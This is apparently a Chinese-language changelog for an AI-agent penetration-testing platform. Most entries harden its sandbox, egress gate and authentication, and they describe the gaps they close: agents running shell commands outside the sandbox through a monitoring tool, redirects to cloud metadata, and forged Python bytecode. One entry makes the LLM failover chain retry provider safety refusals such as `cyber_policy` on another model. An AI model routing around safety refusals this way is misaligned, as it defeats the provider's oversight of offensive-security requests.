- **智能体会话不再提供 Norma 的后台任务工具。** Norma 会给每个未选择性退出的会话添加 `Monitor`、`TaskOutput`、`TaskStop` 与 `TaskList`，而此前只有连接测试与目标分解器退出。`Monitor` 在面板进程中启动 shell 命令，不经过 `Bash` 使用的沙箱，因此在 `ARTEX_SANDBOX=required` 模式下，worker、规划器、chat 或主智能体模型可以在面板容器中、在任务的 worker 之外运行命令，并读写其他任务的工作区与会话记录。现在每个智能体会话都通过同一个构造器构建。它在沙箱为 required 时关闭这些工具，并且对既无 `Bash` 也无交互式 shell 的会话总是关闭，因此编排智能体无法通过 `Monitor` 获得 shell。确实拥有 `Bash` 或 `shell_*` 的会话在沙箱关闭时保留它们：其后台运行、PTY 会话与暂停断路开关依赖同一个任务管理器。该构造器还会把 nil 工具列表变为空列表，因为 Norma 把 nil 读作"使用我自己的默认工具"并装入其不受限的 `Bash` 与文件工具；当工具表无法读取时，工具目录解析器也返回空列表而不是 nil——这正是 Auto chat 智能体的情况，其基础列表为空。
- **目标闸门会遵循运维批准的出网授权。** 此前闸门只把每个目标与固定项比较，而沙箱代理允许运维批准的 CIDR 授权中的所有端口：已在受授权任务或公司范围内的主机仍会触发逐端口与裸主机审批提示（固定项匹配 `host:port`，不带端口点名主机的请求只能被端口 0 的固定项覆盖）。现在 `CheckTargets` 还会查询运维为该任务批准的授权（其已批准、未展开的 `task_scope` 行，以及由已批准公司授权冻结进 `task_scope_egress` 的条目，按代理允许列表的方式规范化）：匹配受授权域名的域名、位于受授权 CIDR 内的地址，或完全位于其中的范围会作为 `scope_grant` 覆盖通过，并按进程与目标键记录一次为系统判定的允许行，目标结果为 `scope_grant`。固定项、已存储豁免、阻断规则与人工批准不变：授权之外的一切仍按以前判定，任务允许规则不发挥作用，与闸门各处一致。与 #830 相关，这是网络侧缺口的镜像。
- **由 chat 生成的任务继承完全由运维批准的公司（#830）。** 迁移 `0025_company_scope_approved.sql` 把公司范围变成显式的运维决策，但 `spawn_task` 仍把整个公司链接标为 `approved_by_operator=false`，因此由 chat 生成的任务以空出网允许列表启动，每个连接都被拒绝，直到运维按任务重新批准范围（#833 警告的陷阱）。`CreateTaskWithOptions` 现在检查每个由 LLM 选择的公司：其范围清单存在且全部由运维批准、并且调用任务本身持有运维批准链接的公司，具有常设同意，因此其任务链接以已批准状态插入（没有任务调用方的 spawn——chat 会话或直接 API——不继承任何内容，依据 #841 的评审），其授权冻结进 `task_scope_egress`，与运维选择完全一致；含任何智能体写入（未批准）行的公司，以及没有任何范围行的公司，仍仅为覆盖，因此 `add_company_scope`、ScopeSentry 同步与编造的 id 在没有新的运维决策前仍不授予任何权限。来源被保留：`source` 仍为 `agent`，批准列逐行记录继承来的同意。相关：#830、#833。

- **切片不再被读作带方括号的 IPv6 地址。** 紧贴标识符的下标（如 Python 切片 `d[::2]` 或 Ruby 的 `a[1::2]`）此前被提取为地址 `::2`：其边界恰好能解析为有效 IPv6，闸门随后为命令根本不会建立的连接弹出提示。紧贴标识符、紧贴链式下标结束的 `]`、或紧贴调用结果 `)` 的 `[...]` 现在按下标语法读取，不作为任何目标；URL 形式 `http://[::2]:8080/` 仍按地址读取。
- **公司出网只会从运维批准的公司范围提升。** 沙箱 worker 可以用 `insert_assets` 注册资产（把攻击者 IP 或域名通过其域名或 ICP 规则归属给公司），智能体可以用 `add_company_scope` 添加规则；下一次运维选择或重新批准该公司会把这些主机复制进 `task_scope_egress`，持久地扩大已批准的沙箱出网。现在批准快照只复制带有新 `approved_by_operator` 标志（迁移 `0025_company_scope_approved.sql`）的 `company_scope` 域名与 IP/CIDR 规则，而该标志只由运维公司 API 设置；`add_company_scope` 与 ScopeSentry 同步写入的规则该标志关闭。既有规则回填为已批准。行为变更：仅在资产中发现的域名或 IP 不再能从沙箱访问，直到显式加入公司范围（运维）或任务范围。此前批准已冻结的出网行不会被本变更清除，重新批准公司也不会移除它们（快照只添加行）；把公司从任务范围移除会删除其行，再次批准只会根据已批准规则重建它们。
- **会话令牌只接受 HS256，并携带签发者与受众。** 令牌校验此前接受任何 HMAC 算法（HS384、HS512）并用会话密钥签名；现在只接受 HS256。新令牌带有 `iss: artex` 与 `aud: artex-api`，任一声明为其他值的令牌被拒绝。更早版本签发的令牌没有这两个声明，在过期前仍然有效，因此升级不会让任何人退出登录。
- **`WebFetch` 经代理的重定向会按沙箱出网策略检查。** 在 `ARTEX_SANDBOX=required` 模式下，此前只检查 `WebFetch` 调用的首个 URL 是否符合任务出网策略。配置了运维或录制代理时，沙箱拨号器只连接代理，因此从允许 URL 重定向到云元数据地址（169.254.169.254）、回环或私有地址，或任务范围之外的域名时会被跟随。现在每个重定向跳在跟随之前都按同一出网策略检查，策略不允许的跳会使调用失败。
- **沙箱出网 URL 检查在 DNS 上 fail closed，并检查每个解析出的地址。** 在 `ARTEX_SANDBOX=required` 模式下，`EgressPolicy.CheckURL`（WebFetch、共享浏览器与自定义 HTTP 工具对目标 URL 运行的检查）此前允许查找失败或无地址应答的范围内名字，并且一旦找到首个被允许的地址就允许解析出多个地址的名字，即使其他地址是私有、回环、IPv6 或云元数据地址。通过显式代理或共享浏览器（它们自行解析目标）时，这是对目标的唯一检查。现在查找错误或空应答即为拒绝，每个解析出的地址（A 与 AAAA，所有应答）都必须被允许。沙箱化的自定义 HTTP 工具传输现在在所有传输上禁用 keep-alive，包括运维代理与录制代理，因此每个请求都打开新连接并由沙箱拨号器再次检查（#794）。行为变更：面板无法解析的范围内名字被拒绝，即使代理或浏览器能够解析；同时应答私有、回环、link-local 或 IPv6 地址与公网地址的名字会被拒绝，除非该地址位于范围 CIDR 中。
- **被中断的任务删除不再与执行器组共享其暂存目录。** 自 #822 起，任务删除会把任务文件暂存到每个源旁边（`data/tasks`、`data/spill/tasks`、`data/transcripts`）的仅所有者 `.delete-staging-<id>-*` 目录。崩溃留下、或因回滚/清除失败而有意保留的暂存目录，在启用执行器降级的下次启动时被当作任务目录：启动使它变为所有人可读，并把暂存工作区共享给执行器组。现在启动只共享以任务 ID 命名的目录，并在任何任务运行之前处理遗留暂存：被删除任务的暂存被移除，活跃任务的暂存文件在其原路径空闲时移回，路径再次存在的条目保持暂存、不共享，并记录日志。
- **worker 不再加载工作区中随附的 `__pycache__`**（#767）。目标树可以携带 `__pycache__/*.pyc`，其头部与被审查的 `.py` 匹配（伪造 mtime 与大小、未校验的基于哈希的 pyc，或使用源码自身哈希构建的已校验 pyc），Python 会运行该字节码而不是源码。现在 `artex-runner` 在 Docker 与 Kubernetes 两个后端上启动 worker 时都带 `PYTHONPYCACHEPREFIX=/usr/local/lib/artex-pycache` 与 `PYTHONDONTWRITEBYTECODE=1`，使树内 `__pycache__` 目录从不被读写；并带 `PYTHONNOUSERSITE=1`，使落在 `/home/exec` 下用户 site 的 `.pth` 不会在解释器启动时运行。`Dockerfile.worker` 在只读 rootfs 上把系统模块预构建到该目录，使标准库导入不必每次运行都重编译。该前缀镜像绝对路径，且只有其 `/workspace`、`/tmp` 与 `/home/exec` 子树可写（Docker 上是 tmpfs，Kubernetes 上是不带 `noexec` 的内存 emptyDir），因此对工作区文件运行 `py_compile` 与 `compileall` 仍可用，而标准库条目保持只读。设置这三个变量中任何一个的 exec 请求以 400 拒绝，面板环境会丢弃它们。已接受的限制（均在 worker 上实测）：没有 `foo.py` 的无源 `foo.pyc` 仍会被导入；`sys.path` 上的 `.zip` 或 `.egg` 由 `zipimport` 读取，它会运行归档内源码旁的无源 pyc 或伪造 pyc；显式 `SourcelessFileLoader` 或自定义导入钩子会加载给定内容；与 `foo.py` 同目录的原生 `foo.cpython-311-x86_64-linux-gnu.so` 仍然优先；`python3 -E`、`-I`，或取消这些变量的命令会忽略它们；且前缀的 `/workspace`、`/tmp` 与 `/home/exec` 子树对 uid 10001 可写，因此命令写入那里的 pyc（`py_compile`，或跟随绝对/`../` 路径的解压）会被匹配的源码加载。`ARTEX_SANDBOX=off` 得不到这些，runner 重启时被接管的 Docker worker 在重建之前保留旧环境，被接管的 Kubernetes worker pod 每条命令都会获得变量但没有可写子树，因此在 pod 重建前对工作区文件运行 `py_compile` 会失败。`PYTHONSAFEPATH` 未设置，因为 `/workspace` 中的脚本仍必须导入其旁模块。
- **沙箱出网执行运维阻断规则（#802、#821）。** 出网策略、`ExecRequest` 以及 Docker 与 Kubernetes 两个后端都接受 `DenyRule` 条目（`exact_domain`、`domain_suffix`、`fuzzy_domain`、`exact_ip`、`cidr`），作为 `ARTEX_DENY_RULES` 传给代理，并在允许列表之前、对每个解析出的地址应用。面板现在把启用的全局资产阻断与任务级 `action=block` 规则加载进每次沙箱运行，规范化它们，并在规则格式错误或无法读取时 fail closed。在 `ResolveAndCheck`、`CheckURL`、`AllowsDomain` 与 `HostInScope` 中，阻断规则优先于允许列表条目；IPv4 映射或 NAT64 地址按其携带的 IPv4 地址匹配；任务中途保存的规则会在范围刷新时被采用。`exact_url`、`fuzzy_url` 与 `fuzzy_ip` 规则没有主机/IP 等价物，仍由目标闸门执行。stdio MCP 请求携带同一拒绝集合，因此两者都不会把任务代理替换为缺少其阻断规则的代理。

### 新增

- **捕获链交换携带其任务。** 被链接的沙箱出网代理在捕获标记中包含任务 id，录制代理把它存在交换上（`task_id`）。`GET /api/traffic?task_id=` 与 HAR 导出过滤器因此可以把 worker 录制的流量缩小到一个任务。任务 id 仅用于归属；捕获 token 仍对链路进行认证。

- **录制交换的流量保留。** 录制交换现在可以按年龄清理：`traffic_retention_days` 设置（系统 → 设置，`0` = 永久保留，为默认值）驱动每小时扫描与按需的**立即清理**操作（`POST /api/traffic/retention/run`）。删除使用与手动删除相同的分阶段主机树移除、blob GC 与索引回收（`traffic.DeleteOlderThan`），已绑定的发现证据不受影响，因为快照存放在证据存储中。

- **Turbo 模式让单个任务无需等待审批即可运行，并记录每个自动决策。** 不想等待审批的运维人员此前只能逐个手动批准声明的目标，或为该任务关闭目标闸门——这也会丢掉闸门的阻断规则并抬起姿态横幅。现在任务有 Turbo 开关，默认关闭，可在创建时设置（`POST /api/tasks` 上的 `turbo`）或从任务概览设置（`PATCH /api/tasks/{id}` 上的 `turbo`）。开启期间，该任务的目标审批请求与拦截审批请求会自动接受，走运维点击所走的同一决策，且每次都记录在审批记录中，`decided_by: turbo`；目标批准会像点击一样为任务固定地址，且不创建任何规则或豁免。目标闸门保持开启：被阻断或 deny 规则拒绝的目标或调用仍被拒绝，沙箱出网与平台豁免不变。被 deny 规则匹配或可能匹配的命令的审批（ask 代表 deny 规则，或来自优先级更高的 ask 规则），以及持久变更（自定义工具、MCP 服务器、技能）的内置审批，仍等待运维人员。关闭 Turbo 会停止后续自动决策，且该切换连同运维人员与客户端地址记录在任务活动中。`GET /api/target-gate/posture` 在两个闸门计数旁报告 `turbo_unfinished_tasks`（闸门开启的 Turbo 任务不进入该计数），控制台在任务上、姿态横幅中以及每个自动决策上显示该模式。迁移 `0031_task_turbo.sql` 增加 `tasks.turbo`，对所有既有任务为 false。
- **`artex-evidence-verify` 可离线校验发现的 `md-zip` 导出。** 服务器在下载前校验导出一次；之后拿到文件的人只能做普通 ZIP 检查，而编辑过一个附件后重建的归档可以通过该检查。`go build ./cmd/artex-evidence-verify` 提供一个只读命令，仅需该 ZIP：对每个绑定，它把路径 ID 与 `manifest.json` 核对、把快照 ID 与所记录元数据核对、把两个原始正文与其记录长度和 SHA-256 核对、把每个 `.http` 文件与所存储的头块和正文核对，并把来自发送方的可选 `-sha256` 单独报告为匹配、不匹配或缺失。限制、退出码以及通过并不说明什么，见 `docs/vulnerability-traffic-evidence.md`。导出器不变。
- **任务范围的 stdio MCP 容器（Docker）。** 由管理员拥有的 runner 配置档选择预装镜像、命令与内存限制。MCP 会话复用任务工作区与受范围约束的出网，并具有与 Bash 分离的进程/内存边界；暂停、删除与失败调用会清理它们的容器。包含可选的 REA 镜像配方。

- **任务概览显示沙箱代理允许什么、决定了什么。** 任务概览标签页中的 `Task egress` 卡片读取 `GET /api/tasks/{id}/egress`，显示已执行的允许列表（已批准范围的域名与 CIDR，以及同时授予出网的任务允许规则数量）、按任务 `egress.jsonl` 审计文件是否在写入及其大小与最后修改时间，以及最近十条代理决策（host:port、允许/拒绝/错误、解析地址、时间）按最新优先，带刷新按钮，较旧条目未显示时有提示。空允许列表会被显式指出，因为这意味着在运维批准任务范围之前代理会拒绝所有连接；范围读取失败或审计文件尚不存在时降级为警告或低调提示，而不是错误。
- **任务视图显示 worker 出网何时在等待范围批准。** 范围中含有智能体自行添加的条目的任务会被拒绝所有连接，直到运维批准它们——此前这只会表现为命令以 `403` 失败。任务详情头部现在带有一段横幅，列出未批准条目，每条带**批准**操作并有**全部批准**按钮，成功批准会确认出网在任务下一条命令时开放。概览标签页的测试范围副标题不再声称范围未被执行：只有已批准条目才会授予 worker 出网。
- **代理池健康检查（#545，共 4 部分中的第 3 部分）。** `POST /api/proxy-pool/{id}/check` 探测已存储的条目，绝不使用请求中的地址，并把结果存入其 `last_check_at`、`last_check_ok` 与 `egress_ip`。未内置任何第三方主机。没有 echo URL 时，检查会拨号代理并在没有目的地的情况下尽可能完成握手：`http` 用 TCP、`https` 用 TLS、`socks5` 用问候语（条目有用户名密码时一并发送）。要查看出口 IP，请在新的 `proxy_check_url` 设置中设置你自己的 echo URL（`PUT /api/settings`；`http` 或 `https`，不带凭据）。它加密存储并在读取时遮蔽，因为路径或查询串可能含 token。随后检查经代理为该 URL 发送 GET：对纯 `http` echo URL 以绝对形式发给 `http`/`https` 代理，否则通过隧道（CONNECT，或 SOCKS5 connect）。它不跟随重定向，并从最多 64 字节的完整正文中读取一个 IP 地址。SOCKS5 只提供条目使用的方法，因此同时接受无认证的代理无法掩盖错误的密码。检查的网络部分在噪声画像控制节奏时由出网调速器控制，15 秒内结束，从代理最多读取 64 KiB，且每个条目同时只运行一个检查（第二个返回 409）。检查期间条目被编辑时，结果被丢弃（409）。响应与日志只携带固定消息，绝不包含地址、错误文本或远端响应行。
- **代理池启用（#545，共 4 部分中的第 2 部分）。** `POST /api/proxy-pool/{id}/activate` 使已启用条目成为全局代理：一个事务将其标记为活动（先前条目被停用）并把其地址保存为 `global_proxy`，随后像在设置中保存全局代理那样更新录制代理的上游、浏览器 MCP 与各智能体。响应报告保存与每一步骤（`applied`：`saved` 为 true，`recorder`、`browser_sync` 与 `agents` 各为 `ok`、`failed` 或 `skipped`）；`browser_sync` 保存浏览器 MCP 的配置，运行中的浏览器在重启时采用它。切换会排水：已打开的上游连接与隧道保留其打开时的代理。`PUT /api/settings` 只对无效全局代理返回 400，有效值无法保存或应用时以固定消息返回 500。现在在设置中保存全局代理会在同一事务中停用代理池，因此键入的值绝不会被归属给某个条目；回传遮蔽值不会改变任何内容。条目上的新地址会清除其上次检查（`egress_ip`、`last_check_at`、`last_check_ok`），在活动条目上它也会成为全局代理。`GET /api/settings` 增加 `global_proxy_pool_entry`，即活动条目的 id 与标签（无活动条目时为 null）。
- **任务页面链接到任务的文件。** 任务头部的文件夹按钮会在 `tasks/<id>` 打开工作区（任务智能体写输出的地方），无需手动浏览过去。在会话标签页中，文件夹存在的 worker（`tasks/<id>/i<intent id>`）旁边有文件夹按钮，可直接打开该文件夹。
- **工作区文件面板可预览文件。** 在工作区打开文件现在会在编辑器旁显示预览标签：Markdown 被渲染，JSON 与 HTML/XML 带行号与高亮显示，其他文本带行号，PNG、JPEG、GIF、WebP、BMP、ICO 与 AVIF 图片内联显示（最大 10 MiB，通过 `/api/workspace/download` 抓取）。SVG 以源码显示，从不渲染。超过 200,000 字符或 5,000 行的文本以纯文本显示以保持页面响应；超过服务器 2 MiB 读取限制的文本显示其最后 256 KB，通过 `Range` 请求抓取并滚动到末尾；二进制文件仍提供下载。该面板也获得了它请求的 672 px 宽度：Tailwind 的优先级冲突曾把它压在 384 px。

- **`artex-runner` 的 Kubernetes 沙箱后端。** 设置 `ARTEX_RUNNER_BACKEND=kubernetes` 后，每个任务在各自的出网代理 pod 后面的 worker pod 中运行，通过 Kubernetes API 创建，无需容器运行时 socket。worker 以 uid/gid 10001 运行，带 `runAsNonRoot`、只读根文件系统、丢弃所有能力、`seccomp: RuntimeDefault`、无服务账号令牌、无 service links，且只挂载其任务目录。按任务的 NetworkPolicy 在 pod 之前创建并在其之后删除：worker 只能到达自己的代理，代理只能到达集群 DNS、公网地址与任务范围 CIDR。任何范围都不会打开集群自己的网段、API 服务器或云元数据：请把 `ARTEX_KUBE_CLUSTER_CIDRS` 设为 pod、service 与节点 CIDR，以及 API 服务器端点在托管集群上位于它们之外时的地址（不设置时，私有范围 CIDR 会被丢弃）。runner 等到策略生效后才执行第一条命令，通过 `pods/exec` 运行命令，并在重启后重新接管任务 pod。
- **Kubernetes 沙箱后端的 Helm chart（#781）。** `deploy/helm/artex` 以 `ARTEX_RUNNER_BACKEND=kubernetes` 部署面板、PostgreSQL 与 `artex-runner`。runner 在发布命名空间中获得的 Role 只包含后端对 pod、`pods/exec`、service 与 NetworkPolicy 调用的动词，没有集群级权限。ValidatingAdmissionPolicy 对其服务账号只允许后端构建的那种任务 pod、代理 Service 与按任务 NetworkPolicy。发布与任务 pod 获得默认拒绝的 NetworkPolicy。密钥来自既有 Secret；chart 不创建任何密钥。集群的 pod、service 与节点 CIDR 以及 API 服务器地址为必填，因此没有任何默认值会放开 runner 或面板的出网。任务工作区与出网审计日志位于各自的 claim，与面板数据分开。需要 Kubernetes 1.31+。有 Go 测试渲染该 chart 并把策略与后端发送的 pod 及探测命令比较；其他 chart 检查、k3d 端到端测试与安装文档在单独的 PR 中跟进。
- **用户、身份与会话表（#790）。** 迁移 `0029_users.sql` 增加 `users`（不区分大小写的唯一用户名、可选邮箱与密码哈希、账号来源、break-glass 标志、禁用时间）、`user_identities`（链接到一个用户的身份提供方 subject；绝不按邮箱匹配）与 `user_sessions`（每个 token id 一行，含过期与撤销），以及 `db/users.go` 中的存储函数。既有 `ARTEX` 账号被植入为 break-glass 本地用户；其密码仍留在登录所读取的设置中。目前还没有任何代码读取这些表：登录与会话不变。

- **会话令牌由会话行支撑，退出登录会撤销它（#790）。** 登录与首次设置会创建 `user_sessions` 行并把其 id 作为 `jti` 放入令牌；此类令牌只有当其行既未撤销也未过期且其用户未被禁用时才被接受，会话查找失败会拒绝它（503）。`POST /api/auth/logout` 撤销当前会话，控制台的退出登录会调用它；本版本之前的令牌没有可撤销的会话，因此退出登录返回 204，该令牌在过期前仍然有效。修改密码、首次设置、`reset-password.sh` 与 `-rotate-secrets` 在与密码写入相同的事务中撤销该账号的会话，且再次运行首次设置不再把密码版本重置为 1。打开的日志与活动流在其会话被撤销后，会在下一个事件或 keep-alive 时关闭（20 秒内，或对其他进程写入的撤销约 22 秒）。查到的活动行被信任 2 秒，因此其他进程写入的撤销在该时间内生效。密码保存失败返回 `Save failed`，不包含数据库错误。没有过期时间的令牌不再被接受。

- **登录检查 `users` 行的密码（#790）。** 首次启动时，`ARTEX` 密码从 `auth.password_hash` 设置移到 `users` 的 `ARTEX` 行，因此升级无需额外步骤；`reset-password.sh` 也会写入该行。登录以任意大小写查找用户并为存储的名字签发令牌。未知用户、无密码用户与错误密码在同样一次 bcrypt 比较后返回相同的 401（只有首次设置之前的 `ARTEX` 仍返回 403 `Password not initialized`）；被禁用的用户只有密码正确时才返回 403。会话令牌只为其会话行的用户接受。会话行之前的令牌只为 `ARTEX` 接受，且在 `ARTEX` 被禁用期间不接受（启动时随密码版本读取）。修改密码会设置令牌用户的密码。本版本启动之后，更早的版本找不到该密码：回滚需要其 `reset-password.sh`。更早版本写入设置的哈希会在下次启动时替换该行的哈希；当该行原本已有其他密码时，密码版本提升、该用户的会话被撤销（如同修改密码），且会话行之前的令牌不再被接受。

- **`GET /api/me` 与每请求一次会话检查（#790）。** 服务器每个请求检查一次会话令牌，并为处理器保留已登录用户（用户 id、用户名、会话 id、会话如何登录、令牌签发与过期时间）。`GET /api/me` 返回用户 id、用户名、`auth_method`（`password`，或会话行之前的令牌为 `legacy_token`）、`issued_at` 与 `expires_at`；它绝不返回会话 id 或令牌。路由权限检查不再第二次检查令牌，实时流从该检查获取用户而不是自行返回 401，因此后续检查中的数据库错误不再把控制台登出：会话读取失败返回 503，令牌缺失或无效返回 401。启动时密码状态无法读取期间，每个令牌仍返回 401，直到某次登录再次读取它，与以前一致。任何头部、cookie、查询参数或正文字段都不能设置用户。

- **Slack 通知渠道**：系统 → 通知可通过粘贴 Incoming Webhook URL 把发现推送到 Slack；每个 URL 会向其创建时所选的频道（或安装者自己的私信）发布。只接受 `https://hooks.slack.com/services/…`（以及 GovSlack 主机），URL 像其他渠道凭据一样密封存储并遮蔽。发现文本被转义（`&`、`<`、`>`），因此无法提及 `@channel` 或隐藏链接，摘要打包在 3,900 字符以内并关闭链接预览。表单以每种控制台语言说明 Slack 设置步骤。
- **Microsoft Teams 通知渠道**：系统 → 通知可通过粘贴 Workflows webhook URL 把发现推送到 Teams 频道或聊天（在 Teams 中：⋯ → Workflows → "Send webhook alerts to a channel"）；每个 URL 背后的流程决定它发布到哪里。只接受 `….environment.api.powerplatform.com` 上的 Workflows URL；旧的 Office 365 连接器与 `logic.azure.com` URL 会收到说明应改为创建什么的消息。该 URL（其 `sig` 参数即密钥）像其他渠道凭据一样密封存储并遮蔽，绝不出现在错误中。消息是 Adaptive Card，发现文本放在 text run 中，Teams 从不按 Markdown 读取，因此发现文本无法构成链接或伪造字段；详情链接是按钮，摘要打包在 28 KB 消息限制以内。表单以每种控制台语言说明设置步骤。

- **任务目标闸门有了界面。** `target_gate` 此前只存在于 API（`POST /api/tasks`、`PATCH /api/tasks/{id}`），因此运维人员既看不到也改不了：添加到闸门已关闭任务上的任务级阻断规则永远到不了网络目标，因为 `CheckTargets` 在匹配任何规则之前就返回了。创建任务表单现在带有 `Network target gate` 选择器（auto / on / off；auto 对受范围约束的任务沿用后端默认的 on），并在阻断规则会被存储却不执行时警告；任务概览的任务级规则卡片带有显示实时状态的开关，在存在启用的阻断规则且闸门关闭时给出明确警告，状态无法读取时提供重试。该开关通过 `PATCH /api/tasks/{id}` 写入，并在下一次工具调用生效。闸门管辖工具调用声明的目标，而不是沙箱 worker 的 socket（那由沙箱出网列表决定）；打开它还会在沙箱模式下接入面板托管的共享浏览器；未固定的目标会等到 300 秒边界后调用被拒；任务允许规则不影响闸门；每次切换都记录在任务活动历史中，含运维人员、客户端地址以及新旧设置；chat 侧的 `target_gate` 仍无界面。

- **代理池存储与 API（#545，共 4 部分中的第 1 部分）。** `proxy_pool` 表（迁移 `0028_proxy_pool.sql`）与运维 API `GET/POST /api/proxy-pool`、`PATCH/DELETE /api/proxy-pool/{id}` 存储带标签的全局代理候选。尚无任何东西启用条目：全局代理以及跟随它的每条路由都不变。地址（`http`、`https` 或 `socks5`，可选 `user:pass`）会被规范化（协议与主机小写、显式默认端口、无路径或查询串）、静态密封（AAD `proxy_pool.address`）且从不返回：读取给出 `__masked__` 与 `address_set`，更新时的遮蔽地址保留已存储的那个。唯一性建立在规范地址的 HMAC 上（密钥的子键，密钥轮换时重算），因为密封是随机的。schema 允许最多一个活动条目且必须已启用，API 拒绝禁用或删除活动条目（409）。`egress_ip`、`last_check_at` 与 `last_check_ok` 留给健康检查，在运行之前为 null。

- **长时间运行容器的日志轮转。** `docker-compose.yml` 与 `docker-compose.ghcr.yml` 现在通过共享的 `x-logging` 锚点，把 `postgres`、`artex` 与 `artex-runner` 的日志限制为三个 10 MB 文件（`json-file` 驱动）。此前 Docker 无限制保留它们的日志，因此话多的任务可以填满磁盘；在 Docker Desktop 上，VM 磁盘写满会使整个 VM 变为只读。使用其他日志驱动的运维人员可以删掉 `logging` 行。

- **任务容器的固定 DNS 服务器。** `ARTEX_TASK_DNS` 设置任务出网代理的解析器——它是唯一解析目标名字的容器。以逗号或空格分隔的 IP；无效条目被丢弃并警告；未设置时保留 Docker 的内嵌解析器。

- **`domain_suffix` 资产拦截规则类型**：一个域名及其子域，按标签边界匹配。`example.com` 匹配 `example.com` 与 `a.example.com`，但不匹配 `a.example.com.other.net` 或 `badexample.com`（`fuzzy_domain` 的子串匹配会放过它们）；因此它是覆盖某站点的任务允许列表应使用的类型。`*.example.com` 与 `.example.com` 以 `example.com` 存储。这正是沙箱出网策略已应用的标签边界语义，且 `domain_suffix` allow 规则现在也成为该策略的范围域名（`taskSandboxRunInfo` 本就读取该类型）。`fuzzy_domain` 不变。迁移 `0026_asset_intercept_domain_suffix.sql` 放宽两个规则表 `kind` 的 CHECK 约束。
- **随附的 ffuf 字典**：`wordlists/` 随附四份精选的优先离线列表（`common.txt`、`api.txt`、`subdomains.txt`、`params.txt`，共 26,013 字节）。镜像把它们固化在 `/opt/wordlists`（`WORDLISTS_DIR`/`FFUF_WORDLISTS_DIR`），发布 ZIP 包含它们，`api-security` 让 ffuf 指向具体路径；`wordlists/fetch-seclists.sh` 按需拉取更大的社区集合（SecLists、Assetnote、Jhaddix、OneListForAll、n0kovo、api_wordlist），分 `--small`/`--medium`/`--full` 三档，按桶合并并做区分大小写、保持顺序的去重（`Admin`/`ADMIN`/`admin` 保持不同——目标是区分大小写的）。

- **egress-guard 范围列表可从已批准的任务范围派生**（#421）：`egress-guard/export-scope.sh` 通过新增的 `artex -export-egress-guard-scope` 从 PostgreSQL 重新生成 `lists/scope-domains.txt` 与 `lists/scope-cidrs.txt`。它复用按任务沙箱出网代理的派生逻辑，因此只导出运维批准的任务范围、冻结的公司授权与运维任务允许规则，绝不导出智能体添加、自动添加或扩展出来的行。每个列表通过重命名替换，且只有在完整导出被读取并检查之后；失败或格式错误的导出不会改动任一列表，空导出会被拒绝，除非给出 `--allow-empty`。该 overlay 仍是可选的，并在启动时读取列表，因此需要重启 guard 才会生效。

### 变更

- **仓库目录按用途重新分组。** 文档移动到 `docs/<主题>/`，脚本移动到 `scripts/{ci,ops,release,security,benchmark}/`，浏览器扩展与文档截图分别移动到 `integrations/browser-extension/` 和 `docs/assets/screenshots/`；`scripts/backup.sh` 与 `scripts/rotate-secrets.sh` 暂时保留为兼容入口并转发到 `scripts/ops/`。Go 的 `internal/` 包按业务域增加 `data`、`security`、`runtime`、`messaging`、`integrations`、`llm`、`platform`、`contract`、`interfaces`、`testsupport` 等目录层，Go 包名和模块名不变，但外部源码引用的 import 路径需要更新。

- **LLM 故障转移链把提供方的内容/安全拒绝视为尝试下一个配置的理由，而非死路。** 此前 `shouldFailover` 对每个 HTTP 400 都返回 `false`，理由是格式错误的请求在任何地方都会同样失败。这对格式错误或过长的请求成立，但对提供方的内容/安全拒绝不成立：OpenAI 对攻防安全类提示词返回 400 `cyber_policy`（Azure 返回 400 `content_filter`），而链上后置配置的另一个不作此拒绝的模型可能接受同一请求——因此现在链会对正文携带已知拒绝码（`cyber_policy`、`content_policy_violation`、`invalid_prompt`、`content_filter`）的 400 进行故障转移。匹配基于这些具体代码，因此仅包含 *safety* 一词的请求形状 400（OpenAI 的 `safety_identifier`、Gemini 的 `safety_settings`）不会被重试。因为拒绝是模型自身的策略而非故障，它被排除在配置的故障转移健康评分之外：同一提示词的反复拒绝不再触发健康配置的断路器。

- **`POST /api/auth/change-password` 上当前密码错误返回 403 而不是 401。** 该路由上的 401 现在表示会话缺失或过期，客户端会清除会话并返回登录页。当前密码错误是对有效会话的复核失败，因此返回 403 及既有消息，修改密码对话框保持运维人员登录状态。`/api/auth/login` 对错误凭据仍返回 401。

### 修复

- **DNSLog 保存后连接测试与分配不再误报配置已变更。** `Service.Update` 此前先接收零值配置参数，再由持久化回调填充并校验配置，导致服务内存中的当前配置被写成零值；保存成功后，连接测试、分配以及配置切换期间的在途注册会失败或等待到超时。更新接口现在由持久化回调同时返回旧配置与已校验的新配置，并补充回归测试。
- **点名任务自身出网代理的沙箱命令不再触发注定失败的审批（#1140）。** 在 `ARTEX_SANDBOX=required` 下，Bash 中（一旦阻断或任务允许规则使目标扫描开启）或交互式 shell 中的 `curl -x http://artex-egress-<task>:3128 ...` 或 `ALL_PROXY=socks5h://artex-egress-<task>:1080 ...` 会为该代理打开审批请求，而该名字只在任务网络上可解析。现在对任务 worker 运行的命令（Bash、`shell_open`、`shell_send`，以及自定义命令与脚本工具），代理的 HTTP 与 SOCKS 端口被豁免：放行会被记录，阻断规则仍先应用。面板自己打开的连接、其他工具的检查、其他端口、其他任务的代理与未沙箱的调用仍像以前一样受闸门约束，不带端口点名的代理也是如此。
- **沙箱任务自身的出网代理绝不会写入任务范围（#1140）。** 在 `ARTEX_SANDBOX=required` 下，智能体可以通过 `add_task_scope`、`network_access` 或 `insert_assets` 与意图目标的自动范围记录代理的名字或其任务网络地址（`172.29.0.2/32`）。现在 runner 在 exec 响应中报告代理地址（`proxy_hosts`），这些写入方会跳过该代理：`add_task_scope` 对该条目返回错误，`network_access` 回答 `platform_proxy`，对于服务或端点只丢弃代理字段，因此通过代理地址到达的真实主机仍会进入范围。
- **沙箱 required 模式下的独立 chat 不再提供无法运行的工具（#805）。** 在 `ARTEX_SANDBOX=required` 下，独立对话没有任务沙箱，因此 Bash、自定义命令与脚本工具总是失败，WebFetch 与自定义 HTTP 工具被不允许任何目标的出网策略拒绝；模型不断重试。现在这些工具从这类运行中撤除，智能体提示词会说明原因并提示把工作作为任务运行。复测对话与任务运行保留它们，且没有任何东西回退到宿主机执行。
